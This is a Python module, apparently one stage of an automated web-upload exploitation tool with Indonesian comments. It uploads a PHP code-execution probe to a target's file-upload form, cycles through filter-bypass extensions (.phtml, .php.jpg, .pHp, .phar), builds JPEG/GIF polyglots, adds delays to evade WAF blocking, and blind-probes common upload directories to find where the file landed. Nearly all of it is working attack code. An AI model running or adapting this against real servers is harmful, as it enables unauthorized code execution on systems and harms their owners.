# stages/s7_payload.py
import re
import os
import time
import random
import string
from core.stage import BaseStage
from core.context import ScanContext

class S7Payload(BaseStage):
    @property
    def name(self) -> str: return "Tahap 7 - Payload PHP"

    def can_run(self, ctx: ScanContext) -> bool:
        return not ctx.aborted and ctx.verdict == "GO"

    def run(self, ctx: ScanContext) -> None:
        print(f"  [{self.name}] Mencoba mengirim file/payload...")
        
        form = ctx.active_form
        action_url = form["action_url"]
        field_name = form["file_fields"][0]

        # P1-1: Generate marker unik
        random_str = "".join(random.choices(string.ascii_lowercase + string.digits, k=6))
        marker_prefix = f"P-{random_str}-"

        # Cek apakah user ngasih file kustom dari terminal
        if ctx.local_file_path and os.path.exists(ctx.local_file_path):
            filename = os.path.basename(ctx.local_file_path)
            with open(ctx.local_file_path, "rb") as f:
                payload_content = f.read()
            print(f"      -> Menggunakan file kustom lo: {filename}")
            extensions = [""] 
        else:
            # Pakai payload bawaan dengan marker dinamis
            payload_content = f'<?php echo "{marker_prefix}".(7*191)."-".php_uname("s")."-".get_current_user(); ?>'.encode('utf-8')
            filename = "p"
            # P1-4: Daftar ekstensi lengkap
            extensions = [
                ".php", ".php5", ".phtml", ".jpg", ".gif", 
                ".php.jpg", ".jpg.php", ".php7", ".pht", ".phar",
                ".inc", ".shtml", ".pHp", ".PHP"
            ]
        
        # Trik 1: Kirim header AJAX (kadang server cuma ngebalas JSON kalau ada header ini)
        ajax_headers = {"X-Requested-With": "XMLHttpRequest"}
        
        for ext in extensions:
            final_filename = f"{filename}{ext}" if ext else filename

            # P1-6: Jeda 1-2 detik biar nggak diblokir WAF/IP Ban
            time.sleep(random.uniform(1.0, 2.0)) 

            # --- LOGIKA POLYGLOT ---
            if final_filename.endswith(".jpg"):
                from payloads.polyglot import create_polyglot
                print(f"         -> Meracik Polyglot JPEG...")
                file_content = create_polyglot(payload_content.decode('utf-8'), "jpeg")
                mime_type = "image/jpeg"
            elif final_filename.endswith(".gif"):
                from payloads.polyglot import create_polyglot
                print(f"         -> Meracik Polyglot GIF...")
                file_content = create_polyglot(payload_content.decode('utf-8'), "gif")
                mime_type = "image/gif"
            else:
                file_content = payload_content
                mime_type = "application/octet-stream"
                
            files = {field_name: (final_filename, file_content, mime_type)}
            print(f"      -> Mengirim: {final_filename}")
            
            try:
                # Tembak dengan header AJAX
                # P2-4: Kirim data_fields bareng file
                res = ctx.client.post(action_url, files=files, data=form.get("data_fields", {}), headers=ajax_headers)
                
                # P0-2: Cari URL SPESIFIK yang mengandung nama file
                match = re.search(r"['\"]?([a-zA-Z0-9_\-/\.]*" + re.escape(final_filename) + r")['\"]?", res.text)
                
                file_url = None
                
                if match:
                    file_path = match.group(1)
                    if not file_path.startswith("/") and not file_path.startswith("http"):
                        file_path = "/" + file_path
                    file_url = str(ctx.target.base_url).rstrip("/") + file_path if not file_path.startswith("http") else file_path
                    print(f"         [v] Upload terkirim. URL: {file_url}")
                else:
                    # Trik 2: BLIND PROBING (Tebak URL karena server cuma ngasih redirect)
                    print("         [~] URL tidak ada di response. Mencoba Blind Probing...")
                    possible_dirs = ["/uploads/", "/files/", "/doc/", "/media/", "/images/", "/assets/"]
                    for d in possible_dirs:
                        test_url = str(ctx.target.base_url).rstrip("/") + d + final_filename
                        check = ctx.client.get(test_url)
                        # Cek apakah status 200 dan isinya beneran file kita (bukan halaman 404)
                        if check.status_code == 200 and ("<?php" in check.text or marker_prefix in check.text):
                            file_url = test_url
                            print(f"         [v] BINGO! Blind probing berhasil: {file_url}")
                            break

                # Simpan percobaan kalau URL ketemu
                if file_url:
                    ctx.attempts.append({
                        "filename": final_filename,
                        "url": file_url,
                        "marker": marker_prefix
                    })
                    break # Stop kalau udah dapet URL
                else:
                    print(f"         [X] Gagal menemukan URL untuk {final_filename}.")
                    
            except Exception as e:
                print(f"         [!] Error upload: {e}")